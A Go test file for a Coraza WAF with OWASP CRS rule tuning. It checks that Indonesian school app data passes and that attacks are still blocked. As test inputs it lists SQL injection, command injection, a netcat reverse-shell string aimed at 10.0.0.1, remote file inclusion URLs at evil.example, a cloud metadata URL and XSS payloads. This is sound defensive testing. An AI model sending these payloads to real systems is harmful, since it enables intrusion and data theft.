package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"aerish.com/coraza-waf/crs"
	"github.com/corazawaf/coraza/v3"
)

const rule920230Probe = "/?parm=%25%37%33%25%36%46%25%36%44%25%36%35%25%37%34%25%36%35%25%37%38%25%37%34%25%35%46%25%33%31%25%33%32%25%33%33%25%33%34"

func TestRuleException920230StrictStillHitsPL3ByteRange(t *testing.T) {
	blockingSite := site{Domain: "example.test", Policy: "strict", Mode: "block"}
	blockingWAF, err := buildSiteWAF(blockingSite, "strict", "")
	if err != nil {
		t.Fatalf("build blocking WAF: %v", err)
	}
	blocked := serveCoraza(blockingWAF, okOrigin(), httptest.NewRecorder(),
		httptest.NewRequest(http.MethodGet, "https://example.test"+rule920230Probe, nil), "blocked")
	if !blocked.Blocked {
		t.Fatalf("probe was not blocked before rule exception: %#v", blocked)
	}

	tunedSite := blockingSite
	tunedSite.RuleExceptions = []ruleException{{RuleID: 920230}}
	tunedWAF, err := buildSiteWAF(tunedSite, "strict", "")
	if err != nil {
		t.Fatalf("build tuned WAF: %v", err)
	}
	allowed := serveCoraza(tunedWAF, okOrigin(), httptest.NewRecorder(),
		httptest.NewRequest(http.MethodGet, "https://example.test"+rule920230Probe, nil), "allowed")
	if !allowed.Blocked {
		t.Fatalf("strict probe unexpectedly passed; PL3 920272 should still block residual %% encoding")
	}
	if allowed.RuleID != "920272" {
		t.Fatalf("probe blocked by rule %s after 920230 exception, want 920272 caveat", allowed.RuleID)
	}
}

// Coraza decodes REQUEST_URI since 3.9. Text that was encoded twice must still be seen.
func TestAddressEncodedTwice(t *testing.T) {
	for _, c := range []struct{ policy, target string }{
		{"basic", "/a.php%2500.jpg"},
		{"basic", "/x?f=a%2500"},
		{"basic", "/x?f=%252e%252e%252f%252e%252e%252fetc/passwd"},
		{"strict", "/ping/%257C%2520id"},
	} {
		waf, err := buildSiteWAF(site{Domain: "example.test", Policy: c.policy, Mode: "block"}, c.policy, "")
		if err != nil {
			t.Fatal(err)
		}
		r := httptest.NewRequest(http.MethodGet, c.target, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		if got := serveCoraza(waf, okOrigin(), httptest.NewRecorder(), r, "twice"); !got.Blocked {
			t.Errorf("%s, %s: not blocked: %+v", c.policy, c.target, got)
		}
	}
}

func TestRuleExceptionUnmarshalLegacyShapes(t *testing.T) {
	var got []ruleException
	if err := json.Unmarshal([]byte(`[920230,"942100",{"id":941100},{"rule_id":932100},{"id":"933100"},{"rule_id":"934100"}]`), &got); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	want := []int{920230, 942100, 941100, 932100, 933100, 934100}
	if len(got) != len(want) {
		t.Fatalf("len = %d, want %d", len(got), len(want))
	}
	for i := range want {
		if got[i].RuleID != want[i] {
			t.Fatalf("got[%d].RuleID = %d, want %d", i, got[i].RuleID, want[i])
		}
	}
}

func okOrigin() http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("ok"))
	})
}

// ---- CRS 911100: method allowlist ---------------------------------------------

const crsTestHost = "sekolah.example.com"

type crsProbe struct {
	method, target, contentType, body string
}

func runCRSProbe(t *testing.T, s site, p crsProbe) detectResult {
	t.Helper()
	if s.Domain == "" {
		s.Domain = crsTestHost
	}
	if s.Mode == "" {
		s.Mode = "block"
	}
	waf, err := buildSiteWAF(s, "standard", "")
	if err != nil {
		t.Fatalf("build WAF for %+v: %v", s, err)
	}
	var req *http.Request
	if p.body != "" {
		req = httptest.NewRequest(p.method, "https://"+crsTestHost+p.target, strings.NewReader(p.body))
		// net/http's server keeps Content-Length in r.Header; httptest only sets the field.
		req.Header.Set("Content-Length", strconv.Itoa(len(p.body)))
	} else {
		req = httptest.NewRequest(p.method, "https://"+crsTestHost+p.target, nil)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")
	req.Header.Set("Accept", "application/json, text/plain, */*")
	if p.contentType != "" {
		req.Header.Set("Content-Type", p.contentType)
	}
	return serveCoraza(waf, okOrigin(), httptest.NewRecorder(), req, "crs-test")
}

func TestCRSAllowedMethodsDefaultAllowsRESTVerbs(t *testing.T) {
	// basic = production policy (PL1), standard = staging (PL2), strict = PL3.
	for _, policy := range []string{"basic", "standard", "strict"} {
		s := site{Policy: policy}
		for _, p := range []crsProbe{
			{http.MethodPut, "/v2/admin/master-kelas/4", "application/json", `{"nama":"VII A","wali_kelas":"Siti Aminah, S.Pd."}`},
			{http.MethodPatch, "/v2/admin/mesin-kartu/12/toggle-active", "application/json", `{"is_active":false}`},
			{http.MethodPut, "/v2/admin/user/166", "application/json", `{"name":"Rizky Ramadhan","email":"rizky.ramadhan@example.com"}`},
			{http.MethodDelete, "/v2/admin/master-kelas/4", "", ""},
			{http.MethodGet, "/v2/admin/master-kelas", "", ""},
			{http.MethodPost, "/v2/admin/master-kelas", "application/json", `{"nama":"X IPA 2"}`},
		} {
			if res := runCRSProbe(t, s, p); res.Blocked {
				t.Errorf("%s: %s %s blocked by %s (%#v)", policy, p.method, p.target, res.RuleID, res)
			}
		}
	}
}

func TestCRSAllowedMethodsStillBlocksTraceAndTrack(t *testing.T) {
	for _, policy := range []string{"standard", "strict"} {
		for _, m := range []string{"TRACE", "TRACK", "CONNECT", "PROPFIND"} {
			res := runCRSProbe(t, site{Policy: policy}, crsProbe{method: m, target: "/"})
			if !res.Blocked || res.RuleID != "911100" {
				t.Errorf("%s: %s / = %#v, want blocked by 911100", policy, m, res)
			}
		}
	}
	// basic (anomaly threshold 10): 911100 alone scores 5, so it is flagged but not
	// blocked - unchanged CRS behaviour, asserted so a future threshold change is seen.
	for _, m := range []string{"TRACE", "TRACK"} {
		res := runCRSProbe(t, site{Policy: "basic"}, crsProbe{method: m, target: "/"})
		if res.Blocked || !res.Detected || res.RuleID != "911100" {
			t.Errorf("basic: %s / = %#v, want detected (not blocked) by 911100", m, res)
		}
	}
}

func TestCRSAllowedMethodsPerSiteOverride(t *testing.T) {
	// A read-only site can narrow the list: PUT is then blocked by 911100 again.
	readOnly := site{Policy: "standard", CRSAllowedMethods: []string{"get", " HEAD ", "OPTIONS"}}
	if res := runCRSProbe(t, readOnly, crsProbe{http.MethodPut, "/v2/admin/user/166", "application/json", `{"name":"Rizky Ramadhan"}`}); !res.Blocked || res.RuleID != "911100" {
		t.Fatalf("PUT on read-only site = %#v, want blocked by 911100", res)
	}
	if res := runCRSProbe(t, readOnly, crsProbe{method: http.MethodGet, target: "/v2/admin/user"}); res.Blocked {
		t.Fatalf("GET on read-only site blocked: %#v", res)
	}
}

func TestCRSAllowedMethodsSanitisesSitesJSON(t *testing.T) {
	var s site
	raw := `{"domain":"sekolah.example.com","crs_allowed_methods":["get","POST","put","PUT","DELETE' \"x","PATCH;","","PROPFIND"]}`
	if err := json.Unmarshal([]byte(raw), &s); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if got, want := crsAllowedMethods(s), "GET POST PUT PROPFIND"; got != want {
		t.Fatalf("crsAllowedMethods = %q, want %q", got, want)
	}
	if got := crsAllowedMethods(site{CRSAllowedMethods: []string{"", "a-b", "GET HEAD"}}); got != defaultCRSAllowedMethods {
		t.Fatalf("all-invalid list = %q, want default %q", got, defaultCRSAllowedMethods)
	}
	if got := crsAllowedMethods(site{}); got != defaultCRSAllowedMethods {
		t.Fatalf("unset list = %q, want default %q", got, defaultCRSAllowedMethods)
	}
	// The sanitised override must still compile into a working engine.
	if res := runCRSProbe(t, s, crsProbe{method: "PROPFIND", target: "/"}); res.Blocked {
		t.Fatalf("explicitly allowed PROPFIND blocked: %#v", res)
	}
}

// ---- CRS 932236: `id` arg name and NextAuth callbackUrl ----------------------

func TestRule932236AllowsIdArgName(t *testing.T) {
	for _, policy := range []string{"standard", "strict"} {
		for _, target := range []string{"/v2/admin/user?id=166", "/v2/admin/siswa?id=5", "/v2/admin/user?id=5&page=1"} {
			if res := runCRSProbe(t, site{Policy: policy}, crsProbe{method: http.MethodGet, target: target}); res.Blocked {
				t.Errorf("%s: GET %s blocked by %s (%#v)", policy, target, res.RuleID, res)
			}
		}
	}
	// CORS preflight to the same URL (seen blocked on staging as OPTIONS /v2/admin/user).
	if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{method: http.MethodOptions, target: "/v2/admin/user?id=166"}); res.Blocked {
		t.Errorf("OPTIONS preflight blocked: %#v", res)
	}
}

func TestRule932236StillBlocksCommandInjection(t *testing.T) {
	for _, target := range []string{
		"/v2/admin/user?id=;id;",         // value of the `id` arg is still inspected
		"/v2/admin/user?id=5;id",         // separator + command inside the value
		"/v2/admin/user?q=;id;",          // any other arg
		"/v2/admin/user?id=166&cmd=;id;", // `id` name excluded, other args are not
		"/run?cmd=%60id%60",              // attack-suite backtick probe
	} {
		res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{method: http.MethodGet, target: target})
		if !res.Blocked || res.Threat != "rce" {
			t.Errorf("GET %s = %#v, want blocked as rce", target, res)
		}
	}
	// An arg NAME that is a command chain is still caught (only the bare `id` name is excluded).
	res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{method: http.MethodGet, target: "/v2/admin/user?%3Bid%3B=1"})
	if !res.Blocked {
		t.Errorf("command-injection arg name passed: %#v", res)
	}
}

const nextAuthIdleCallback = "%2Fsignin%3Freason%3Didle-timeout"

func TestRule932236AllowsNextAuthSignoutCallbackURL(t *testing.T) {
	form := "application/x-www-form-urlencoded"
	for _, p := range []crsProbe{
		{http.MethodPost, "/api/auth/signout", form, "csrfToken=4f1d2c9b7e6a8d3f0c5b1a2e9d8c7b6a&callbackUrl=" + nextAuthIdleCallback + "&json=true"},
		{http.MethodPost, "/api/auth/signout", form, "csrfToken=4f1d2c9b7e6a8d3f0c5b1a2e9d8c7b6a&callbackUrl=%2Fsignin&json=true"},
		{http.MethodPost, "/api/auth/callback/credentials", form, "username=siti.aminah&password=Kelas7A%212026&csrfToken=4f1d2c9b7e6a8d3f0c5b1a2e9d8c7b6a&callbackUrl=https%3A%2F%2F" + crsTestHost + nextAuthIdleCallback + "&json=true"},
	} {
		// basic = production (PL1, 932236 not active), standard = staging (PL2).
		// strict (PL3) is NOT covered: 932190 "wildcard bypass" also matches the
		// `/...?` shape of any callbackUrl there.
		for _, policy := range []string{"basic", "standard"} {
			if res := runCRSProbe(t, site{Policy: policy}, p); res.Blocked {
				t.Errorf("%s: %s %s blocked by %s (%#v)", policy, p.method, p.target, res.RuleID, res)
			}
		}
	}
}

func TestRule932236CallbackURLExclusionIsPathScoped(t *testing.T) {
	form := "application/x-www-form-urlencoded"
	// A shell payload in callbackUrl outside /api/auth/ is still inspected by the 932236
	// variant (the idle-timeout URL itself no longer matches anywhere: whole-word end).
	res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPost, "/api/pengumuman", form, "callbackUrl=%2Fsignin%3Bid"})
	if !res.Blocked || res.RuleID != crs932236VariantID {
		t.Errorf("callbackUrl outside /api/auth/ = %#v, want blocked by 932236 variant %s", res, crs932236VariantID)
	}
	if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPost, "/api/pengumuman", form, "callbackUrl=" + nextAuthIdleCallback}); res.Blocked {
		t.Errorf("idle-timeout callbackUrl outside /api/auth/ blocked by %s", res.RuleID)
	}
	// A real shell payload in callbackUrl on the signout endpoint is still caught by
	// the remaining RCE/LFI rules.
	res = runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPost, "/api/auth/signout", form, "csrfToken=4f1d2c9b&callbackUrl=%2Fsignin%3Bcat+%2Fetc%2Fpasswd&json=true"})
	if !res.Blocked {
		t.Errorf("shell payload in signout callbackUrl passed: %#v", res)
	}
	// Other signout args are still fully inspected by 932236.
	res = runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPost, "/api/auth/signout", form, "csrfToken=;id;&callbackUrl=%2Fsignin&json=true"})
	if !res.Blocked {
		t.Errorf("command injection in signout csrfToken passed: %#v", res)
	}
}

// The public staging attack suite (tests/waf/*.sh) sends its SQLi probes in `?id=`.
// Before the `!ARGS_NAMES:id` exclusion they were all stopped by 932236 on the arg
// NAME; they must still be blocked, now by the SQLi rules on the arg VALUE.
func TestRule932236ExclusionKeepsAttackSuiteIdProbesBlocked(t *testing.T) {
	for _, policy := range []string{"basic", "standard"} {
		for _, target := range []string{
			"/products?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users",
			"/item?id=1%27%20OR%20%271%27%3D%271",
			"/item?id=1%27%20AND%20SLEEP%285%29--%20-",
			"/p?id=1%2F%2A%2A%2FuNiOn%2F%2A%2A%2FsElEcT%2F%2A%2A%2F1%2C2%2C3",
			"/q?id=1%3B%20DROP%20TABLE%20users%3B--%20",
		} {
			res := runCRSProbe(t, site{Policy: policy}, crsProbe{method: http.MethodGet, target: target})
			if !res.Blocked {
				t.Errorf("%s: GET %s passed: %#v", policy, target, res)
			} else if res.RuleID == "932236" {
				t.Errorf("%s: GET %s still attributed to 932236 (arg-name exclusion not applied)", policy, target)
			}
		}
	}
}

// ---- 932236 separator-only variant (crs932236.go) ----------------------------

// Real school data that stock 932236 blocks at PL2 because the value STARTS with a
// Unix command word (ip, id, ls, top, ping, ...). Reported on staging 2026-11-14:
// PUT /v2/admin/master-pelajaran/45 with kode_pelajaran "IPS".
func TestRule932236VariantAllowsSchoolData(t *testing.T) {
	body := `{"id":45,"nama_pelajaran":"Ilmu Pengetahuan Sosial","kode_pelajaran":"IPS","jenis":"","kategori":"","kkm":70,"urutan":0,"deskripsi":"","aktif":true}`
	for _, policy := range []string{"standard", "strict"} {
		if res := runCRSProbe(t, site{Policy: policy}, crsProbe{http.MethodPut, "/v2/admin/master-pelajaran/45", "application/json", body}); res.Blocked {
			t.Errorf("%s: staging IPS body blocked by %s (%#v)", policy, res.RuleID, res)
		}
	}
	for _, v := range []string{"IPA", "IPS", "IPA 1", "X IPA 2", "XI IPS 3", "Idris Saputra", "Ida Ayu Putri", "Idul Adha",
		"Identitas Siswa", "Top Up Saldo", "Ping Pong", "Make Up", "LS", "Lsm Pendidikan", "Su Hendra"} {
		b, _ := json.Marshal(map[string]any{"id": 12, "nama": v, "kode": v, "kkm": 70})
		if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/master-pelajaran/12", "application/json", string(b)}); res.Blocked {
			t.Errorf("JSON value %q blocked by %s", v, res.RuleID)
		}
		q := "/v2/admin/siswa?search=" + strings.ReplaceAll(v, " ", "+")
		if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{method: http.MethodGet, target: q}); res.Blocked {
			t.Errorf("query value %q blocked by %s", v, res.RuleID)
		}
	}
}

func TestRule932236VariantStillBlocksShellContext(t *testing.T) {
	for _, v := range []string{";id;", "; id", "|id", "| id", "IPS;id", "IPA|cat /etc/passwd", "$(id)", "`id`", "\nid", "&& id",
		"; ls -la /", "; nc -e /bin/sh 10.0.0.1 4444", "nohup id"} {
		b, _ := json.Marshal(map[string]any{"id": 45, "kode_pelajaran": v, "kkm": 70})
		res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/master-pelajaran/45", "application/json", string(b)})
		if !res.Blocked {
			t.Errorf("JSON kode_pelajaran %q passed: %#v", v, res)
		}
	}
	// basic (PL1, production) keeps CRS semantics: the PL2 variant does not run.
	res := runCRSProbe(t, site{Policy: "basic"}, crsProbe{method: http.MethodGet, target: "/v2/admin/user?q=;id;"})
	if res.RuleID == crs932236VariantID {
		t.Errorf("PL2 variant ran on basic policy: %#v", res)
	}
}

func TestCRSWordVariantDerivation(t *testing.T) {
	rules, replaced := crsRCEVariants()
	if len(rules) != 2 || replaced[932235] != crs932235VariantID || replaced[932236] != crs932236VariantID {
		t.Fatalf("variants not derived from embedded CRS (replaced=%v); stock rules would be kept", replaced)
	}
	all := strings.Join(rules, "\n")
	if strings.Contains(all, "(?:^") {
		t.Errorf("932236 variant still has the start-of-value alternative")
	}
	if strings.Contains(all, crsDelimiter) {
		t.Errorf("| id at the end of a value would pass")
	}
	if strings.Count(all, crsWordEnd+`"`) != 2 {
		t.Errorf("whole-word end missing from a variant")
	}
	for _, want := range []string{"id:" + crs932236VariantID + ",", "id:" + crs932235VariantID + ",",
		"tag:'paranoia-level/1'", "tag:'paranoia-level/2'", "inbound_anomaly_score_pl1", "inbound_anomaly_score_pl2",
		"tag:'attack-rce'", `"@lt 1"`, `"@lt 2"`, "REQUEST_FILENAME|REQUEST_COOKIES|REQUEST_COOKIES_NAMES|ARGS_NAMES|ARGS|XML:/*"} {
		if !strings.Contains(all, want) {
			t.Errorf("variants missing %q", want)
		}
	}
	// An unexpected CRS layout is an error, and the engine does not start (checkCRS).
	for _, broken := range []string{"", "SecRule ARGS \"@rx (?i)foo\" \\\n    \"id:932236,\\\n    phase:2\"\n"} {
		if _, err := buildCRSWordVariant(broken, crsWordVariants[1]); err == nil {
			t.Errorf("buildCRSWordVariant(%q) = nil error, want an error", broken)
		}
	}
}

// Regression: the first deploy used a compile-time SecRuleUpdateTargetById 932236,
// which failed the WHOLE site compile (edge drops the host) once 932236 was removed by
// a rule exception or the RCE protection toggle.
func TestRule932236RemovalPathsStillCompile(t *testing.T) {
	off := false
	for name, s := range map[string]site{
		"rule_exceptions 932236":        {Policy: "standard", RuleExceptions: []ruleException{{RuleID: 932236}}},
		"rule_exceptions 932236 strict": {Policy: "strict", RuleExceptions: []ruleException{{RuleID: 932236}}},
		"rule_exceptions 932235+931130": {Policy: "standard", RuleExceptions: []ruleException{{RuleID: 932235}, {RuleID: 931130}}},
		"protection.rce off":            {Policy: "standard", Protection: protectionCfg{RCE: &off}},
	} {
		s.Domain, s.Mode = crsTestHost, "block"
		if _, err := buildSiteWAF(s, "standard", ""); err != nil {
			t.Errorf("%s: compile failed: %v", name, err)
		}
	}
	// A 932236 rule exception disables the variant too (operator intent).
	s := site{Policy: "standard", RuleExceptions: []ruleException{{RuleID: 932236}}}
	if res := runCRSProbe(t, s, crsProbe{method: http.MethodGet, target: "/v2/admin/user?q=;id;"}); res.RuleID == crs932236VariantID || res.RuleID == "932236" {
		t.Errorf("932236 exception left %s active: %#v", res.RuleID, res)
	}
}

// nginx/ModSecurity parity: the same exclusions file on stock CRS (932236 present,
// no Go variant) must compile and fix the two original false positives.
func TestAuthExclusionsConfOnStockCRS(t *testing.T) {
	conf, err := os.ReadFile(filepath.Join("..", "..", "local", "waf", "aerish-auth-exclusions.conf"))
	if err != nil {
		t.Fatalf("read exclusions: %v", err)
	}
	waf, err := coraza.NewWAF(coraza.NewWAFConfig().WithRootFS(crs.FS).WithDirectives(strings.Join([]string{
		"Include @coraza.conf-recommended",
		"Include @crs-setup.conf.example",
		`SecAction "id:10000001,phase:1,pass,nolog,t:none,setvar:tx.blocking_paranoia_level=2"`,
		`SecAction "id:10000002,phase:1,pass,nolog,t:none,setvar:tx.inbound_anomaly_score_threshold=5"`,
		"Include @owasp_crs/*.conf",
		string(conf),
		"SecRuleEngine On",
	}, "\n")))
	if err != nil {
		t.Fatalf("compile stock CRS + exclusions: %v", err)
	}
	probe := func(method, target, body string) detectResult {
		var req *http.Request
		if body != "" {
			req = httptest.NewRequest(method, "https://"+crsTestHost+target, strings.NewReader(body))
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			req.Header.Set("Content-Length", strconv.Itoa(len(body)))
		} else {
			req = httptest.NewRequest(method, "https://"+crsTestHost+target, nil)
		}
		req.Header.Set("User-Agent", "Mozilla/5.0")
		req.Header.Set("Accept", "*/*")
		return serveCoraza(waf, okOrigin(), httptest.NewRecorder(), req, "parity")
	}
	if res := probe(http.MethodGet, "/v2/admin/user?id=166", ""); res.Blocked {
		t.Errorf("stock CRS: ?id=166 blocked by %s", res.RuleID)
	}
	if res := probe(http.MethodPost, "/api/auth/signout", "csrfToken=4f1d2c9b&callbackUrl="+nextAuthIdleCallback+"&json=true"); res.Blocked {
		t.Errorf("stock CRS: signout blocked by %s", res.RuleID)
	}
	if res := probe(http.MethodGet, "/v2/admin/user?id=;id%20-u", ""); !res.Blocked {
		t.Errorf("stock CRS: ?id=;id -u passed")
	}
}

// Command words embedded in ordinary Indonesian words, after a newline / `;` / `=`
// in multi-line free text (quiz and material descriptions). Reported on staging
// 2026-11-14: PUT /v2/admin/online-quiz/122 with "Evaluasi singkat ...".
func TestRule932236VariantAllowsEmbeddedWords(t *testing.T) {
	for _, v := range []string{
		"Evaluasi singkat untuk Pertemuan 08 - Pendalaman Latihan Akhir Semester.",
		"Tujuan:\nEvaluasi hasil belajar\nIPA terpadu",
		"Mapel: IPA; IPS; Bahasa Indonesia",
		"Langkah 1\nIdentifikasi masalah\nLangkah 2\nIde pokok paragraf",
		"Penilaian=Evaluasi akhir",
		"Catatan guru;\nIdul Adha libur",
	} {
		b, _ := json.Marshal(map[string]any{"judul": "Kuis Matematika", "deskripsi": v, "durasi": 30})
		if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/online-quiz/122", "application/json", string(b)}); res.Blocked {
			t.Errorf("deskripsi %q blocked by %s", v, res.RuleID)
		}
	}
	// PL1 (production basic): stock 932235 scored "\nEvaluasi" as critical; the variant must not.
	b, _ := json.Marshal(map[string]any{"deskripsi": "Tujuan:\nEvaluasi hasil belajar\nIPA terpadu"})
	if res := runCRSProbe(t, site{Policy: "basic"}, crsProbe{http.MethodPut, "/v2/admin/online-quiz/122", "application/json", string(b)}); res.Blocked || res.Detected {
		t.Errorf("basic: multi-line deskripsi flagged by %s (%#v)", res.RuleID, res)
	}
	// The same words used as real shell commands after a separator still block.
	for _, v := range []string{"Evaluasi;eval $(id)", "IPA\nid", "x;ip addr", "x;ipconfig", "x;cat /etc/hosts", "x;python3 -c 1", "x;ls", "x; ls -la"} {
		b, _ := json.Marshal(map[string]any{"deskripsi": v})
		if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/online-quiz/122", "application/json", string(b)}); !res.Blocked {
			t.Errorf("deskripsi %q passed: %#v", v, res)
		}
	}
}

// ---- CRS 931130: off-domain URLs in JSON bodies -------------------------------

// Reported on staging 2026-11-14: PUT /v2/admin/online-course/1 (thumbnail_url, signed
// asset URL) and PUT /v2/admin/online-course/material/19 (youtube_url).
func TestRule931130AllowsJSONURLFields(t *testing.T) {
	for target, body := range map[string]string{
		"/v2/admin/online-course/1":           `{"title":"Matematika Kelas VII","thumbnail_url":"https://cdn.example.com/2026%2F03%2F13%2Fsampul-matematika.jpg?Expires=1794672000&OSSAccessKeyId=LTAI5tAbCdEfGh&Signature=AbCd%2BEf0123Gh%3D","is_published":true}`,
		"/v2/admin/online-course/material/19": `{"title":"Persamaan Linear","youtube_url":"https://www.youtube.com/watch?v=ScMzIvxBSi4","content_url":"https://docs.example.com/materi.pdf","image_url":"https://cdn.example.com/sampul.png","gambar_url":"https://cdn.example.com/gambar.png"}`,
		"/v2/admin/online-course/2":           `{"materials":[{"youtube_url":"https://www.youtube.com/watch?v=ScMzIvxBSi4"}],"website":"https://www.example.org/profil"}`,
	} {
		// strict (PL3) is not covered: 920230 (signed URL %2F) and 932190 (`?v=` wildcard)
		// fire there. No site uses strict.
		for _, policy := range []string{"basic", "standard"} {
			if res := runCRSProbe(t, site{Policy: policy}, crsProbe{http.MethodPut, target, "application/json", body}); res.Blocked {
				t.Errorf("%s: PUT %s blocked by %s (%#v)", policy, target, res.RuleID, res)
			}
		}
	}
}

func TestRule931130StillCoversNonJSONAndPL1RFI(t *testing.T) {
	// Query and form values keep 931130.
	if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{method: http.MethodGet, target: "/index.php?page=https://evil.example/shell.txt"}); !res.Blocked || res.RuleID != "931130" {
		t.Errorf("query off-domain URL = %#v, want 931130", res)
	}
	if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPost, "/upload.php", "application/x-www-form-urlencoded", "file=https%3A%2F%2Fevil.example%2Fshell.txt"}); !res.Blocked || res.RuleID != "931130" {
		t.Errorf("form off-domain URL = %#v, want 931130", res)
	}
	// JSON args still see the PL1 RFI rules: IP-literal URL (931100).
	if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/online-course/1", "application/json", `{"thumbnail_url":"http://169.254.169.254/latest/meta-data/"}`}); !res.Blocked {
		t.Errorf("JSON IP-literal URL passed: %#v", res)
	}
	// A site that removes 931130 still compiles (runtime ctl, not a compile-time ref).
	off := false
	for name, s := range map[string]site{
		"rule_exceptions 931130":       {Policy: "standard", RuleExceptions: []ruleException{{RuleID: 931130}}},
		"protection.fileinclusion off": {Policy: "standard", Protection: protectionCfg{FileInclusion: &off}},
	} {
		s.Domain, s.Mode = crsTestHost, "block"
		if _, err := buildSiteWAF(s, "standard", ""); err != nil {
			t.Errorf("%s: compile failed: %v", name, err)
		}
	}
}

// ---- JSON URL fields: CRS 932200 / 941130 --------------------------------------

func signedAssetURL(name string) string {
	return "https://cdn.example.com/2026%2F04%2F27%2F" + url.PathEscape(name) +
		"?Expires=3554458618&OSSAccessKeyId=LTAI5tAbCdEfGh&Signature=AbCdEf0123GhIjKl4567MnOpQrs%3D"
}

// Reported on staging 2026-11-14 10:31Z: PUT /v2/admin/online-course/material/60
// (932200, uploaded "User Guide(Outline Optimized Version)" PDF) and /130, /131
// (941130, w3.org .../xhtml/... PDF link).
func TestJSONURLFieldsAllowUploadedFileNames(t *testing.T) {
	urls := []string{
		"https://cdn.example.com/2026%2F04%2F27%2F02%20User%20Guide%28Outline%20Optimized%20Version%29-pdf.pdf?Expires=3554458618&OSSAccessKeyId=LTAI5tAbCdEfGh&Signature=AbCdEf0123GhIjKl4567MnOpQrs%3D",
		"https://www.w3.org/WAI/ER/tests/xhtml/testfiles/resources/pdf/dummy.pdf",
		signedAssetURL("RPP Matematika.pdf"), signedAssetURL("Modul Ajar (Revisi 2).pdf"), signedAssetURL("Bab 1 & 2.pdf"),
		signedAssetURL("Soal UTS [Kelas VII].pdf"), signedAssetURL("Rekap Nilai; Semester 1.xlsx"), signedAssetURL("Materi #1.pdf"),
		signedAssetURL("Kisi-kisi {PTS}.pdf"), signedAssetURL("Tugas_1-2 = final.pdf"), signedAssetURL("Catatan Bu Siti's.docx"),
	}
	for _, u := range urls {
		for _, field := range []string{"content_url", "thumbnail_url", "contentUrl", "url"} {
			b, _ := json.Marshal(map[string]any{"title": "Materi Bab 1", field: u})
			for _, policy := range []string{"basic", "standard"} {
				if res := runCRSProbe(t, site{Policy: policy}, crsProbe{http.MethodPut, "/v2/admin/online-course/material/60", "application/json", string(b)}); res.Blocked {
					t.Errorf("%s: %s=%.80s blocked by %s", policy, field, u, res.RuleID)
				}
			}
		}
		// Nested (materials[].content_url).
		b, _ := json.Marshal(map[string]any{"materials": []any{map[string]any{"content_url": u}}})
		if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/online-course/2", "application/json", string(b)}); res.Blocked {
			t.Errorf("nested content_url=%.80s blocked by %s", u, res.RuleID)
		}
	}
}

func TestJSONURLFieldsStillInspected(t *testing.T) {
	for _, v := range []string{
		"javascript:alert(document.cookie)",
		`https://cdn.example.com/a.png"><script>alert(1)</script>`,
		`https://cdn.example.com/a.png" onerror="alert(1)`,
		"https://cdn.example.com/a.pdf;id",
		"https://cdn.example.com/a.pdf' OR '1'='1",
		"http://169.254.169.254/latest/meta-data/",
	} {
		b, _ := json.Marshal(map[string]any{"content_url": v})
		if res := runCRSProbe(t, site{Policy: "standard"}, crsProbe{http.MethodPut, "/v2/admin/online-course/material/60", "application/json", string(b)}); !res.Blocked {
			t.Errorf("content_url %q passed: %#v", v, res)
		}
	}
	// Sites removing these rules still compile (update is emitted before removals).
	for _, id := range []int{920230, 932200, 941130, 942430} {
		s := site{Domain: crsTestHost, Mode: "block", Policy: "standard", RuleExceptions: []ruleException{{RuleID: id}}}
		if _, err := buildSiteWAF(s, "standard", ""); err != nil {
			t.Errorf("rule_exceptions %d: compile failed: %v", id, err)
		}
	}
	off := false
	if _, err := buildSiteWAF(site{Domain: crsTestHost, Mode: "block", Policy: "standard", Protection: protectionCfg{XSS: &off, RCE: &off}}, "standard", ""); err != nil {
		t.Errorf("xss+rce protection off: compile failed: %v", err)
	}
}
